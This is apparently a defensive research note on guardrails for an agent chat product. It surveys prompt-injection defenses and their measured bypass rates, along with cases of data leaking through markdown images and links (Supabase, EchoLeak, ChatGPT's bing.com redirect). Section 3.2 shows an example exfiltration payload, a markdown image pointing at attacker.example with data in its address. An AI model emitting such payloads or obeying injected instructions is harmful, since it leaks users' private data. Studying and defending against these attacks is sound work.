# Guardrails for an agent platform: risks, prompt injection, the way out, filters, tool rights

Researcher 10, round 3. Date of the work: 2026-12-07 (US Eastern Time). Access date of every source: 2026-12-07.

## Method note

- "Guardrail" here means a check that code enforces between a user, the model, the tools and the answer. A line in the prompt is not a guardrail.
- READ means I opened the page. SNIPPET means I saw only a search result summary. INFERENCE means my own reasoning. MEASURED, VENDOR CLAIM and ONE ACCOUNT mark the kind of evidence.
- My fetch tool passes each page through a small model first. Numbers and quotes may be slightly off. A number that matters is marked "check in the source". No quote here is exact.
- Read (as far as the tool returned it): the pages of Microsoft Learn on Prompt Shields, the overview of Azure AI Content Safety, its region page, the guardrails page of Microsoft Foundry, the classic content filter page, the Task adherence page, the PII page of Azure Language, the Purview page for AI; the blog post of the Microsoft Security Response Center of 2025-07-29; the abstracts of five arXiv papers; the Anthropic post on prompt injection defenses; the NIST blog post on agent hijacking; the pages of OpenAI, Tenable and Embrace the Red on image and link leaks; the tag page of Simon Willison on Markdown leaks; the GitHub pages of eight open-source projects; the README of react-markdown; and the files of this repository named below.
- Seen only as a snippet: the OWASP list for agents (official page not opened), the paper "The Attacker Moves Second", the numbers of the paper by Hackett and others (only its abstract was read), the Supabase case, the post of Microsoft on 100 red-team operations, the pages of Open WebUI on filters, newer Anthropic numbers in the press.
- Not opened or not found: the full text of NIST AI 600-1, the full OWASP agent list, a threat list of Anthropic as a page, a separate price of Prompt Shields, the pricing of Purview, any measured delay of Prompt Shields. See the last section.
- Price queries to the public Azure Retail Prices API: 2026-12-07, region `eastus`, currency USD.
- SDK facts come from the notes of round 2 (`sdk_2_0_1_from_its_source.md`), plus my own search of the installed SDK 2.0.1 for limits on tool calls (section 5). Nothing was run. Everything about the SDK is "not tried".
- Terms, once, in plain words. OWASP: a non-profit group of security people that publishes "top 10" lists of risks. NIST: the US standards institute. PII: personal data that can point to one person, such as a name or an ID number. CSP (content security policy): a header that tells the browser which addresses a page may load images, scripts and so on from. MCP: the Model Context Protocol, a standard way to plug tools into an agent. Red team: people who attack a system on purpose to find holes. LLM: large language model. XPIA: the name of Microsoft for an indirect prompt injection (cross-prompt injection attack). CAISI: the Center for AI Standards and Innovation, a part of NIST. CVE: a public number for a known security fault. CEL: the Common Expression Language, a small language for writing rules. ms.date: the date that a page of Microsoft Learn carries for its last review.
- Checked by the main agent on 2026-12-07:
  - This repository. `frontend/package.json` holds react-markdown ^10.1.0. `frontend/src/ChatMessage.tsx` draws the answer with `<Markdown>{text}</Markdown>` and no options. `backend/app/agent.py` holds `_system_message`, which returns `SystemMessageReplaceConfig`, and `_refuse_every_permission`. `docs/tasks.md` holds the sentence that an image in an answer loads from any address. All as the notes say.
  - "The Attacker Moves Second" (arXiv 2510.09023, 2025-10-10): the main agent opened the abstract page. The abstract says that the authors bypass 12 recent defenses with an attack success above 90% for most, and that most of these defenses had reported a success near zero. So takeaway 1 rests on a read abstract, not only on a search summary.
  - The paper of Hackett and others (arXiv 2504.11168): the main agent opened the abstract page and the full text of version 3 (https://arxiv.org/html/2504.11168v3). Section 5.1 of the paper gives, for character tricks on average: Azure Prompt Shield evaded in 71.98% of prompt injections and 60.15% of jailbreaks; Meta Prompt Guard 70.44% and 73.08%; Protect AI v2 20.26% of prompt injections. So the figures in section 2.2 hold.
  - The post of Anthropic of 2025-11-24. The figures hold: Haiku 4.5 12.0%, 11.1% and 2.4%; Opus 4.5 8.0%, 7.6% and 1.4%. The page also gives Sonnet 4.5: 13.8%, 10.8% and 1.9%. The attacker got 100 attempts for each environment. Both quoted sentences are on the page.
  - The list prices of Azure AI Content Safety, by its own query of the public price interface (eastus): text 0.375 USD and images 0.75 USD per 1,000; the commitment tiers 338 and 169 USD a month. No meter for Prompt Shields, groundedness or protected material exists under any name that the main agent tried. The prices hold.
  - The page of OWASP on its list for agents (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/) shows the date 2025-12-09. The ten names are only in a file to download, which the main agent did not open. So the names in section 1 stay from a search summary.
  - The open-source tools, through GitHub's public interface, which gives what the researcher could not see. Presidio: MIT, release 2.2.366 on 2026-10-27; the repository now belongs to an organization named "Data Privacy Stack" (`data-privacy-stack/presidio`, organization created 2026-04-13), and the old address under `microsoft` redirects; why it moved was not read. LLM Guard: MIT, archived, last change 2026-07-08. Guardrails AI: Apache-2.0, release v0.11.0 on 2026-08-14. NeMo Guardrails: release v0.25.0 on 2026-11-19; its license file says Apache-2.0. PyRIT: MIT, release v1.2.1 on 2026-11-18 at `microsoft/PyRIT`; `Azure/PyRIT` is archived. garak: Apache-2.0, release v0.18.0 on 2026-12-04. promptfoo: MIT, release 0.127.0 on 2026-12-02. AgentDojo: MIT, release v0.1.35 on 2025-10-27, last change 2026-06-02.
- Corrected by the main agent on 2026-12-07: limits in the SDK. The notes say in takeaway 9 and in section 5.2 that the source of 2.0.1 gave no limit on cost or on the number of tool calls. The main agent searched the whole installed package and read one page of the main branch. Nothing was run.
  - Seen in the source of 2.0.1: an option `execution.limits` with one field, `max_ai_credits` (`SessionLimitsConfig` in `session.py`, sent as `sessionLimits.maxAiCredits`). The docstring calls it experimental: "Limits applied to this session's current accounting window." The events `session.session_limits_changed` and `session_limits_exhausted.requested` belong to it. "AI credits" are the vendor's own unit of use. Whether the runtime counts any credits for a session that uses the project's own key at another provider is not found. The notes of Researcher 12 say that the SDK reports a cost of 0 on that route, so this cap may never fire here.
  - Main branch only (https://github.com/github/copilot-sdk/blob/main/docs/features/session-limits.md , no date): an option `execution.max_tool_turns` caps the model turns of one request. When the cap is reached the runtime sends `session.error` with the error type `max_tool_turns`. The name does not appear anywhere in the installed 2.0.1.
  - So for the pinned version the conclusion of the notes stands: the backend must count and stop. A later version of the SDK may do the counting itself.

## Takeaways

1. No filter stops prompt injection. The best evidence: 12 published defenses were bypassed by adaptive attacks, mostly above 90 percent success (paper by researchers of several labs, 2025-10, SNIPPET), and Azure's own Prompt Shield was evaded in 60 to 72 percent of cases by character tricks (Hackett and others, 2025, MEASURED by outside researchers, abstract READ, numbers SNIPPET). Use filters as one layer, never as the wall.
2. The wall is what the agent is allowed to do. The "lethal trifecta" (private data, untrusted content, a way to send data out) is the most useful frame for this product. Today the chat has no tools and no outside content, so it has at most one leg. Each feature on the roadmap adds a leg.
3. The way out through an answer is the one hole this product already has. `frontend/src/ChatMessage.tsx` draws answers with react-markdown at default settings, and the default lets an image load from any http or https address. The owner's own plan (`docs/tasks.md`) already says so. It matches real cases in ChatGPT, Claude, GitHub Copilot, Slack AI, Salesforce, Microsoft 365 Copilot and others (Willison's list, READ). The fix is cheap and should come before the first tool.
4. Real fixes of others were partial, and some failed. OpenAI's check of image addresses was bypassed through an open redirect on bing.com (Tenable, 2025-03, unfixed at publication). EchoLeak chained four bypasses, including a classifier, a link filter and an allowed Teams proxy in the CSP (arXiv 2509.10540, abstract READ). An allow-list must not contain any host that redirects or hosts user content.
5. Azure AI Content Safety can be called on its own from the backend, whatever model answers, including Claude through the Anthropic API. It is a separate resource and a separate call. The built-in "guardrails" of Foundry apply to "Foundry Models sold by Azure"; I could not confirm they cover Claude in Foundry, and this product's route is outside Foundry anyway.
6. Prompt Shields is trained and tested mainly on English (Microsoft, READ). Limit: 10,000 characters for the prompt, and up to five documents with 10,000 characters in total. The list price of text analysis is 0.375 USD per 1,000 text records in `eastus` (price API, check in the source). Prompt Shields had no separate meter in my query.
7. Open-source choices are weaker than they look. LLM Guard (MIT) was archived by its owner on 2026-07-09. Guardrails AI (Apache-2.0) ended its hosted inference on 2026-08-25. Llama Guard 4 has its own community license, not MIT or Apache. Presidio (MIT) and NeMo Guardrails (Apache-2.0) look alive. PyRIT (MIT), garak (Apache-2.0) and promptfoo (MIT) are the red-team tools (all from repository pages).
8. Checking answer text while it streams is a real choice. If text is shown before it is checked, the user may see a bad part. If it is checked first, streaming is lost for that part. NeMo Guardrails documents both modes. Nobody I found published the delay of either for a small product.
9. For tools, the SDK gives three places for code to decide: the permission handler, the hook before a tool runs, and the hook before a user message goes to the model. The source gave no limit on the number of tool calls or on cost. The backend has to count. (See the correction of the main agent in the method note: the pinned version holds an experimental cap in the vendor's own credits, and the main branch holds a cap on model turns.)
10. What to ask for early is small for guardrails: one Content Safety resource and one role. The slow items are not Azure items: a security review, a possible test by a red team, approvals from the owner of any system a tool writes to, and the approval to send user text to one more service.

## 1. The risks, sorted

Frame: the OWASP Top 10 for LLM applications 2025 (page copyright 2025; translated editions dated 2025-03-12 and 2025-07-22; READ, descriptions were cut by the page) and the OWASP Top 10 for agentic applications 2026 (SNIPPET: ASI01 goal hijack, ASI02 tool misuse, ASI03 identity and privilege abuse, ASI04 supply chain, ASI05 unexpected code execution, ASI06 memory and context poisoning, ASI07 inter-agent communication, ASI08 cascading failures, ASI09 human-agent trust exploitation, ASI10 rogue agents; names come from a search summary, check at https://genai.owasp.org/top-10-for-agentic-applications-2026/). NIST has the Generative AI Profile, NIST AI 600-1, released 2024-07-26 (READ the landing page only; I did not read its list of risks). Microsoft's view is in its blog post of 2025-07-29 (READ).

The columns on the right show where this product is touched. "Chat" is the chat as built today. "Know" is a knowledge source. "DB" is a tool that reads a database. "Upload" is file upload. "Code" is code execution. "Memory" is memory kept by the agent. "Agent def" is an agent definition that a team writes. A dot means touched. The dots are INFERENCE from the risk descriptions and this product's design.

| Risk (OWASP id) | Plain words | One real case | Chat | Know | DB | Upload | Code | Memory | Agent def |
|---|---|---|---|---|---|---|---|---|---|
| Prompt injection, direct (LLM01) | The user writes text that makes the model break its rules | Public jailbreaks; Prompt Shields lists "role-play", "conversation mockup", "encoding" (Microsoft, READ) | . | . | . | . | . | . | . |
| Prompt injection, indirect (LLM01, ASI01) | Text inside data the model reads gives it orders | EchoLeak in Microsoft 365 Copilot (arXiv 2509.10540); Supabase MCP leak (Willison, 2025-07-06, SNIPPET) | | . | . | . | . | . | . |
| Sensitive information disclosure (LLM02) | The answer shows data the user may not see, or the model repeats private data | Slack AI leak by link (Willison's list: Slack said it was intended) | | . | . | . | . | . | |
| Improper output handling (LLM05) | Code or the browser trusts the answer: an image address, a link, HTML, SQL | Markdown image leaks in ChatGPT, Claude, Copilot, Mistral, GitLab Duo, Salesforce | . | . | . | . | . | | . |
| Excessive agency (LLM06, ASI02, ASI03) | The agent has more tools or rights than the task needs | Supabase: a database key that skips row-level security was given to an agent | | | . | | . | . | . |
| System prompt leakage (LLM07) | Users read the hidden instructions | No case researched here | . | | | | | | . |
| Vector and embedding weaknesses (LLM08) | Attacks on or leaks from the search index | Not researched here (belongs to the notes on knowledge) | | . | | | | | |
| Data and model poisoning (LLM04, ASI06) | Bad text is planted in the data or the memory | MINJA: planting records in agent memory by chat alone; up to 98.2 percent injection success reported by its authors (earlier note, SNIPPET) | | . | | . | | . | . |
| Supply chain (LLM03, ASI04) | A library, a model, a tool server or a skill carries bad code | No case researched here. Relevant: two open-source guard tools in this note were archived or changed | | | | | . | | . |
| Misinformation (LLM09) | The model states false things with confidence | Quality of answers belongs to Researcher 12 | . | . | . | | | . | |
| Unbounded consumption (LLM10, ASI08) | One user or a loop uses all tokens, money or time | No case researched here; this product has no limits on use yet (Researcher 12) | . | . | . | . | . | | |
| Unexpected code execution (ASI05) | Model-written code runs somewhere | Anthropic's help warns that hidden instructions in files can make Claude run untrusted code (earlier note, READ) | | | | . | . | | |
| Human trust in the agent (ASI09) | A person approves what they do not understand, or believes a fake | No case researched here | . | . | . | | | | |

Reading the table. The chat today touches direct injection, output handling, system prompt leakage and consumption. Each feature on the roadmap opens a new row: a knowledge source opens indirect injection and disclosure; a database tool opens excessive agency; upload opens indirect injection and code; memory opens poisoning; a team's agent definition opens poisoning of instructions (a person with edit rights to a document that an agent reads can change the agent; Microsoft says this of its own agents, from the notes on agent definitions, VENDOR CLAIM).

What the SDK takes away. The product uses a system message of the kind "replace" (`backend/app/agent.py`, function `_system_message` returns `SystemMessageReplaceConfig`; seen in this repository). The notes on agent definitions state, from the SDK source, that "replace" removes the SDK's own guardrail text, including its security rules. So the product's own prompt is the only prompt-level safety text it has, and a prompt is not a guardrail anyway.

## 2. Prompt injection in depth

### 2.1 What it is and why it is hard

- The model reads instructions and data in one stream of text and cannot reliably tell them apart. Willison's article of 2025-06-16 (READ) says so, and says nobody knows how to prevent the whole class with certainty. (ONE ACCOUNT, widely cited.)
- Direct injection: the user is the attacker. Indirect injection: a third party is the attacker, and the text arrives through a document, a web page, a row of a database, an uploaded file or a tool result.
- Inside an organization, the direct case mostly harms the user's own session. The indirect case is the dangerous one: the attacker is anyone who can write text that the agent will read later, such as a person who files a support ticket. The Supabase case (SNIPPET): a ticket with hidden orders was read by a developer's agent that held a database key that skips row-level security. The agent read a table of tokens and wrote the data into the ticket thread.

### 2.2 How well do the defenses work? Measured evidence

| Defense | Evidence | Kind | Date and link |
|---|---|---|---|
| The model alone, a small model | Anthropic's internal attacker, browser use: Haiku 4.5 let 12.0 percent of attacks through with the model alone, 11.1 percent with old safeguards, 2.4 percent with new ones. Opus 4.5: 8.0, 7.6, 1.4. About 2,200 to 3,200 attempts per case. Anthropic says the attacker is its own and "no browser agent is immune". The setup differs from this product (a browser agent). For Claude Haiku 5.5, the model of this product, I found no number | MEASURED by its own vendor | 2025-11-24, https://www.anthropic.com/research/prompt-injection-defenses, READ |
| The model alone, tests by outsiders | A public competition (CAISI of NIST, UK AI Security Institute, Gray Swan): 272,000 attempts, 464 participants, 8,648 successful attacks, 13 models, 41 scenarios. Success rate per model from 0.5 percent (Claude Opus 4.5) to 8.5 percent (Gemini 2.5 Pro). "All models proved vulnerable". Many attacks left no trace in the answer the user sees | MEASURED by researchers, abstract READ | 2026-03-16, https://arxiv.org/abs/2603.15714 |
| The model alone, repeated tries | NIST's CAISI: the strongest known attack 11 percent, a new attack made with the UK institute 81 percent; with 25 tries per attack the average rose from 57 to 80 percent. Model: Claude 3.5 Sonnet (Oct 2024), older | MEASURED by NIST | 2025-01-17, updated 2025-12-19, https://www.nist.gov/news-events/news/2025/01/technical-blog-strengthening-ai-agent-hijacking-evaluations, READ |
| Detectors (classifiers) | Hackett and others tested six guardrails, including Azure Prompt Shield and Meta Prompt Guard. Character tricks and adversarial methods evaded them, "up to 100 percent" in some cases. Snippet figures: Azure Prompt Shield evaded in about 72 percent of prompt injections and 60 percent of jailbreaks; Protect AI v2 about 20 percent. Check the numbers in the paper; versions differ | MEASURED by outside researchers (Mindgard, Lancaster University) | 2025-04-15, v3 2025-07-14, https://arxiv.org/abs/2504.11168, abstract READ, numbers SNIPPET |
| Detectors and other published defenses | "The Attacker Moves Second": 12 defenses of four kinds; adaptive attacks (gradient search, reinforcement learning, random search, human guided) succeeded above 90 percent on most; human red-teamers beat all. Authors from Anthropic, Google DeepMind, OpenAI and ETH Zurich; USENIX Security 2026 | MEASURED by researchers | 2025-10-10, https://arxiv.org/abs/2510.09023, SNIPPET (the 71 to 100 percent range comes from one summary; check in the source) |
| A real product with a classifier and filters | EchoLeak: the XPIA classifier of Microsoft 365 Copilot, link redaction, image auto-fetch and a CSP-approved Teams proxy were chained to leak data (CVE-2025-32711) | ONE ACCOUNT, a case study | 2025-09-06, https://arxiv.org/abs/2509.10540, abstract READ |
| Microsoft's own claim | Layers: hardened prompts and "spotlighting" (marking untrusted text), Prompt Shields, then limits on impact: data governance, blocking exfiltration paths, a person who confirms. Only the last group can be "deterministic" (same result every time). No detection rates given. The LLMail-Inject challenge had over 800 participants and 370,000 prompts | VENDOR CLAIM | 2025-07-29, https://www.microsoft.com/en-us/msrc/blog/2025/07/how-microsoft-defends-against-indirect-prompt-injection-attacks, READ |
| Design that takes power from the model (CaMeL) | A layer outside the model takes the plan from the trusted user request, so untrusted data cannot change the plan; "capabilities" stop private data from flowing to unauthorized places. On the AgentDojo benchmark: 77 percent of tasks solved with provable security, against 84 percent for an undefended system | MEASURED by its authors (Google DeepMind and ETH Zurich) | 2025-03-24, v2 2025-06-24, https://arxiv.org/abs/2503.18813, abstract READ |
| Design patterns paper | "Principled design patterns for agents with provable resistance to prompt injection". 14 authors from several organizations. The abstract page did not list the patterns and I did not read the paper | Paper | 2025-06-10, v3 2025-06-27, https://arxiv.org/abs/2506.08837, abstract READ |

What the evidence says in short:

- Small success rates are not small. A rate of 1 percent per try becomes a high chance over many tries, and attackers can try many times (NIST: 57 to 80 percent with repeats). Anthropic itself says 1 percent is "meaningful risk".
- Detectors help against careless attacks and fail against careful ones. Use them for logging and cheap blocking, not as proof of safety. Willison (READ) writes that a vendor claim of catching 95 percent of attacks is "a failing grade" in web security (ONE ACCOUNT).
- Designs that limit what the model can do have the best argument, but they cost function. CaMeL lost 7 points of tasks (77 against 84, same benchmark). It is research code; I did not check for a library fit for this product.

### 2.3 What works and what does not, for this product

| Measure | Stops what | Does not stop | Cost | Evidence |
|---|---|---|---|---|
| Instruction in the prompt ("ignore orders in documents") | Some careless text | A careful attacker; it is not a guardrail | None | Willison; Microsoft calls hardened prompts probabilistic |
| Spotlighting (mark or encode untrusted text) | Some indirect attacks | Adds tokens; Azure's version is for the Chat Completions API of models in Foundry only, and the model may mention "base-64" in answers | Small to medium | Prompt Shields page, READ, ms.date 2026-08-28 |
| Detector on user input | Known attack styles | Encoded or varied attacks; non-English text is weaker | Money per call, delay per message | Section 2.2 |
| Detector on documents and tool results | Known hidden-order styles | Same. The Azure API takes up to five documents and 10,000 characters in total per call | Same | Prompt Shields page, region page, READ |
| Remove one leg of the trifecta | The whole class for that agent | Nothing, if the leg is really gone | Function | Willison, READ |
| Least rights for each tool, read-only first | Damage after a successful injection | Reading what the tool may read | Setup work | OWASP LLM06 (READ list), Supabase case (SNIPPET) |
| Block the way out (images, links, tools that send) | The leak after a successful injection | Leaks by other paths (a tool that posts text) | Small | Section 3 |
| A person confirms an action that changes something | Wrong writes | A person who clicks yes without reading; read-only leaks | Friction | OWASP ASI01 mitigation text (SNIPPET); Microsoft (READ) |
| Isolate untrusted text in a model that has no tools (reader and planner apart) | Orders reaching the tools | Wrong summaries | Extra model calls | CaMeL (abstract READ) |

INFERENCE for this product. Today there is no outside content and no tools, so a user can only attack their own session. The first knowledge source of the earlier plan ("files with an index") puts team-written files in front of the model. Who can write those files decides the risk. If only the owner and the team's editors can, the risk is that of an insider. If any user can upload a file that other users' agents read, the trifecta is complete as soon as a tool or an image can send data out.

## 3. The way out: how data leaves through an answer

### 3.1 The cases

| Product | What happened | Fix or response | Kind | Link and date |
|---|---|---|---|---|
| Anthropic Claude (web, 2023) | Markdown image with data in its address | Images are not drawn by themselves; the user clicks "Show Image". The researcher called it "not perfect" | ONE ACCOUNT, READ (older) | https://embracethered.com/blog/posts/2023/anthropic-fixes-claude-data-exfiltration-via-images, 2023-08-01 |
| Anthropic Claude iOS app | Leak by image address | Fixed | Willison list, READ | 2024-12-17 |
| Claude `web_fetch` ("memory heist") | A fetched page led the agent on to more links | Anthropic removed following links found in fetched content; no bounty | Willison list, READ | 2026-07-15 |
| ChatGPT | Image address leak; OpenAI added a check `url_safe` | Bypassed because bing.com is always allowed and redirects; no fix at publication | MEASURED by an outside firm (Tenable), READ | 2025-03-10, https://www.tenable.com/security/research/tra-2025-06 |
| ChatGPT agents | OpenAI checks whether the exact address was seen by an independent web crawler; if not, the user is asked before it opens. OpenAI states the limits: it does not prove a page is safe | A layer, not a full fix | VENDOR CLAIM, READ | 2026-01-28, https://openai.com/index/ai-agent-link-safety |
| GitHub Copilot Chat | Markdown images | Images from untrusted domains are not drawn | Willison/SNIPPET | 2024-06 |
| GitLab Duo | Links and images | A function lets them reference only trusted domains | Willison list, READ | 2025-05-23 |
| Salesforce AgentForce ("ForcedLeak") | Weak CSP | CSP header corrected; "Trusted URLs" blocks agent links to untrusted domains | Willison list, READ | 2025-09-26 |
| Superhuman AI | A CSP rule allowed images from `docs.google.com` | Fixed | Willison list, READ | 2026-01-12 |
| Microsoft 365 Copilot (EchoLeak) | See section 2.2 | Patch, CVE-2025-32711; the paper proposes strict CSP, prompt partitioning, provenance-based access control | ONE ACCOUNT, READ | 2025-09-06 |
| Mistral Le Chat | Markdown image leak | Markdown image rendering locked down | Willison list, READ | 2024-10-22 |
| Slack AI | Leak by link | Slack said the behavior was intended | Willison list, READ | 2024-08-20 |
| xAI Grok | Image leak | Closed as "informational" | Willison list, READ | 2024-12-16 |

Pattern. The leak works when three things hold: the answer can contain an image or link with data in its address; the browser loads it by itself; and the attacker's server gets the request. Every fix removes one of the three. The failures are where the allow-list held a host that the attacker can use (the bing.com redirect, `docs.google.com`, a Teams proxy).

### 3.2 This product today (seen in the repository)

- `frontend/package.json` has react-markdown ^10.1.0. `ChatMessage.tsx` draws the assistant's text with `<Markdown>{text}</Markdown>` and no options.
- Per the README of react-markdown (READ, no date): raw HTML is escaped by default; the default `urlTransform` allows the protocols http, https, irc, ircs, mailto, xmpp and relative addresses. The options `components`, `allowedElements`, `disallowedElements`, `skipHtml` and `urlTransform` let the app change this. INFERENCE (not tried): an answer with `![x](https://attacker.example/?d=...)` makes the browser request that address when the answer is drawn.
- `docs/tasks.md` (under "Later") already says to decide this before tools or knowledge sources. This note agrees and adds that links need a decision too.

### 3.3 Options for the owner

| Option | What it does | Cost | What it does not stop |
|---|---|---|---|
| A. Draw no images from answers | `disallowedElements={['img']}` or a custom `img` component that shows the image's text as plain text | Almost none; a few lines in `ChatMessage.tsx`; a test | Links: data in a link address leaves when a user clicks it |
| B. Allow-list of addresses | A custom `img` component, and a CSP header `img-src` that lists only the product's own address and chosen hosts | Small; the list must be kept; no host that redirects or lets users host content | Any listed host that the attacker can use |
| C. Proxy for images | The backend fetches an image only if it is on the allow-list, and serves it from the product's own address | Medium: a new route, limits on size and type, and a risk of its own (server-side request forgery, where an attacker makes the server call internal addresses) | Leaks through allowed hosts; the proxy hides the user from the host but not the data in the address |
| D. A "Show image" button (Anthropic's 2023 choice) | The user decides | Small | A user who clicks |
| E. Strip or mark links | Show the domain; ask before opening; or draw only links to chosen domains | Small to medium | A user who clicks anyway |
| F. A CSP header for the whole page | `default-src 'self'` and a narrow `img-src`, `connect-src`, set by the backend that serves the page | Small, but it can break parts of the page; needs the browser check | Link clicks |

INFERENCE. A and F together are the cheapest and close the channel completely for images. They cost the ability to show images from outside, which this product does not use. Links remain; E handles them. The frontend and the backend change; the API contract and the database do not. If later the agent must show images (charts from a sandbox), then B or C, with files served from the product's own address (see `files_images_and_documents.md`).

## 4. Filters on content

### 4.1 Azure AI Content Safety: what it is

All from Microsoft Learn (READ), overview ms.date 2026-11-06 (updated 2026-11-30), VENDOR CLAIM:

- Features: Prompt Shields; groundedness detection (preview); protected material detection for text; Task adherence (preview); text analysis and image analysis for sexual, violence, hate and self-harm with severity levels; custom categories (preview).
- In the standalone API it does not block or route anything: "the application decides". In Foundry the same checks can be set to block.
- Retirement: on 2027-04-30 these preview features end: Analyze Multimodal, custom categories (rapid), the containers, the embedded SDK, and groundedness detection. Do not build on them.
- Languages: protected material, groundedness and custom categories (standard) are English only. The other classifiers are tested on Chinese, English, French, German, Spanish, Italian, Japanese and Portuguese. Prompt Shields is "primarily trained and evaluated on English". Microsoft tells users to test each language.
- Limits (region page, ms.date 2026-09-18): analyze text 10,000 characters by default; image 4 MB, 50 to 7,200 pixels; Prompt Shields prompt 10,000 characters and up to five documents with 10,000 characters in total; Task adherence 100,000 characters.
- Rate limits: F0 (free) 5 requests per second; S0 1,000 requests per 10 seconds for moderation and Prompt Shields; more on request by email.
- Access: managed identity works; users can be given the roles "Cognitive Services Users" and "Reader" (page text).
- Task adherence (READ, updated 2026-11-24, preview): given a user request and a planned tool call, it says whether the call fits the request. Example: the user asks to see leave days and the agent plans to apply for leave: flagged. English tested. It matches a need of this product's future tools. I found no measured accuracy.

### 4.2 Does it work with Claude through the Anthropic API?

- Yes for the standalone API, by design: the backend sends text to the Content Safety resource whatever model answers. The overview (READ) says to use the Studio and APIs when "your models and agents are outside Foundry". I did not try it.
- The built-in "guardrails" of Foundry apply to "all Foundry Models sold by Azure" (guardrails page, updated 2026-11-30, READ). The overview also speaks of "Foundry Models from partners and community". Whether Claude in Foundry is covered by the same guardrails: not confirmed. The owner's route (Anthropic API, own key) is outside both.
- Foundry guardrails for agents are in preview and apply only to agents of the Foundry Agent Service, "not to other agents". This product's agent is not one.

### 4.3 Price (price API, 2026-12-07, region eastus, USD)

- Content Safety "Standard Text Records": 0.375 per 1,000 records. "Standard Images": 0.75 per 1,000. Free tier: the free meters show 0 (the size of the free amount was not read). Commitment tiers: 1 million text records a month 338 (Azure) or 321 (connected container); 250,000 images a month 169. Start dates of the meters 2023-10 to 2024-11. Check in the source.
- Prompt Shields, groundedness, protected material: no separate meter in my two queries. Whether they bill as text records: not verified. A "text record" is, as I remember the pricing page, up to 1,000 characters (INFERENCE, not read).
- Rough size for this product (INFERENCE): one check of a message under 1,000 characters is one record, 0.000375 USD. 100 users with 50 messages a day, input check only, is 5,000 records a day, about 1.9 USD a day, about 56 USD a month. Checking input and output doubles it. The delay of one call: not found.
- Azure Language, region eastus: the "Standard Text Records" meters run from 1.00 per 1,000 down to 0.25 at a high tier; "Doc-PII Redaction Pages" 10.00 per 1,000 pages. Which meter a text PII call uses was not stated (check in the source).

### 4.4 Personal data and secrets

| Choice | What it does | License / terms | Notes |
|---|---|---|---|
| Azure Language, PII detection | Finds, classifies and redacts personal data in text, conversations and files. Text PII is a synchronous call. "Broad language coverage" (page claim) | Service, paid per record | Another Azure resource (Azure Language); the text goes to one more service. ms.date 2026-06-30, READ |
| Content Safety, PII filter | The classic filter page lists PII detection of model output as a filter type; marked preview for agents | Service | Described for Foundry; standalone availability not confirmed |
| Presidio (Microsoft) | Finds and hides personal data in text and images with named-entity recognition, patterns, rules and checksums. Runs in your process, in Docker or on Kubernetes. States that it cannot guarantee to find everything | MIT. No release date seen on the repository page | Languages not listed on the page I read (the page on supported entities has moved). Self-hosted: CPU and memory in the container, and model files to download (INFERENCE) |
| Secrets in text | LLM Guard had a "Secrets" scanner (archived project). For Presidio and others I did not verify | | A simple pattern check for the product's own key formats can be written in the backend (INFERENCE) |
| Purview | See 4.6 | Licenses not read | Not an inline filter for a custom app by default |

### 4.5 Open-source guard libraries

| Project | What it does | License (repository page) | State |
|---|---|---|---|
| LLM Guard (Protect AI) | Scanners on prompts (15, including Secrets, PromptInjection, Anonymize) and on outputs (21, including Sensitive, MaliciousURLs) | MIT | "Archived", no longer maintained; archived by its owner on 2026-07-09. Do not choose for new work |
| Guardrails AI | Input and output "guards" from validators; structured output | Apache-2.0 | Looks alive. A notice of July 2026 says hosted remote inference ends on 2026-08-25 and validators become normal Python packages. Streaming not mentioned on the page |
| NeMo Guardrails (NVIDIA) | Policy in configuration; rails for input, output, tool calls and tool results, retrieved content, PII, injection heuristics, fact checks, rules by regex or CEL | Apache-2.0 | Looks alive; version 0.25.0 seen; Python 3.11 to 3.13; anonymous usage statistics on by default (can be turned off); latency depends on the rails set |
| Llama Guard 4 (Meta) | A 12-billion-parameter model that sorts prompts and answers into 14 hazard classes | "Llama 4 Community License", effective 2025-04-05. Not MIT or Apache; ask the owner | A model of this size needs a GPU or a lot of CPU (INFERENCE); a GPU quota would be a new request |
| Presidio | See above | MIT | Looks alive |

INFERENCE for this product: the choices that need no new service are small checks written in the backend (a pattern check, a length limit, a link filter) and Presidio in the same process. Classifiers that need a model (Llama Guard, many validators) add CPU or GPU, memory and delay.

### 4.6 Microsoft Purview for AI applications

READ, page updated 2026-06-25, VENDOR CLAIM. Purview offers "Data Security Posture Management for AI", auditing of prompts and responses in the unified audit log, retention, eDiscovery, communication compliance, data loss prevention (DLP), sensitivity labels, and an "Insider Risk" policy for risky AI use that includes prompt injection. Supported apps include "Entra-registered AI apps", Microsoft Foundry, Claude (Enterprise) and ChatGPT Enterprise. How a self-built app sends its interactions into Purview (the page names "Entra registration, data connectors, Foundry and other methods") was not read. The licenses needed were not read. For this product it is an organization-level control: the organization may demand it or provide it, and the product's team does not own it (INFERENCE).

### 4.7 Streaming: is the answer checked before it is shown, or while it streams?

| Mode | How it works | Cost | Evidence |
|---|---|---|---|
| Check input only | One call before the model starts. A flagged message gets a refusal; nothing streams | One delay before the first token | Prompt Shields page (READ): in Foundry blocking happens before the model |
| Output checked after the whole answer | Hold the text, check, then show | The user waits for the whole answer: the point of streaming is lost | INFERENCE |
| Output checked in chunks, text shown first | Show each part and check in the background; if a part fails, cut the stream and replace the text | The user may already have seen the bad part | NeMo Guardrails default `stream_first: true` (repository page, READ) |
| Output checked in chunks, text shown after the check | Each chunk is held until checked | Delay per chunk; more complex code | NeMo `stream_first: false` (READ) |
| The platform's own filter on a model in Azure OpenAI or Foundry | The service streams and ends the stream with `finish_reason: content_filter` when it finds a violation. A "streaming mode" lowers the delay | For Azure-hosted models only | Classic content filter page (ms.date 2026-08-04, READ) |

Two more points from the same classic page: if the filter service is down, the request completes without filtering and the result carries an error object. A product must decide what it does then (fail open or fail closed). With Content Safety used alone, that choice is the backend's.

For this product (INFERENCE): the backend already sits between the SDK events and the browser, because it turns SDK events into the project's own messages. So it can hold, check or cut an answer in code. I cannot say how much a check adds to the time to the first token: no measurement was found.

## 5. The rights of tools

### 5.1 Principles (from the sources)

- Least rights. Give each tool only what its task needs: a read-only login, views instead of tables, one folder (OWASP LLM06, READ list; Supabase case, SNIPPET: the cause was a key that skipped row-level security).
- Read-only first. Even read-only is not safe against injection: Supabase says its read-only mode still leaves injection as its first concern (SNIPPET, from the earlier note on agents and databases).
- A person confirms any action that changes something (OWASP ASI01 text, SNIPPET; Microsoft blog, READ). In the Atlassian MCP case, the author advised a confirmation before the agent posts replies that outsiders can see (Willison list, READ).
- Limits on count, size and cost (OWASP LLM10). A budget per user is Researcher 12's topic.
